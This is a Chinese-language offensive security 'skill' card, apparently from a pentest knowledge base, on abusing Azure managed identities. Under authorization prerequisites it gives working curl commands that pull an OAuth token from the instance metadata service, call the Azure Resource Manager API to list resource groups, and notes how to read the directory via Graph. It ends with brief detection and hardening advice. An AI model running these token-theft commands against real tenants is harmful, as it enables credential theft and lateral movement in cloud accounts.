---
title: "Azure：托管身份越权（利用）"
severity: critical
product: ""
versions: ""
ports: ""
keywords: "azure,托管身份越权,利用,next-gen,cloud,azure-managed-identity-attack,md,｜云安全·攻击利用阶段｜msi,是云内横向核心,实例身份,订阅资源映射,——,利用手法"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/cloud/azure-managed-identity-attack.md"
---

# Azure：托管身份越权（利用）

> 域：云安全 · 阶段：攻击利用 · 难度：进阶
> 定位：MSI 是云内横向核心：实例身份 → 订阅资源映射 —— 利用手法

## 目标与场景
基于侦察结果实施最小化利用验证，每步留证据（命令+输出），不破坏业务。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# IMDS 取 token 后调 ARM 全 API
TOKEN=$(curl -s -H Metadata:true 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/' | python -c 'import json,sys;print(json.load(sys.stdin)["access_token"])')
curl -s -H "Authorization: Bearer $TOKEN" https://management.azure.com/subscriptions/SUB/resourceGroups?api-version=2021-04-01
# 图 API token：resource=https://graph.microsoft.com/ → 读目录
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 命令权限不足时先确认身份与角色边界，再申请授权扩面

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：azure
- 用 skill_search 检索：managed-identity
- 用 skill_search 检索：利用
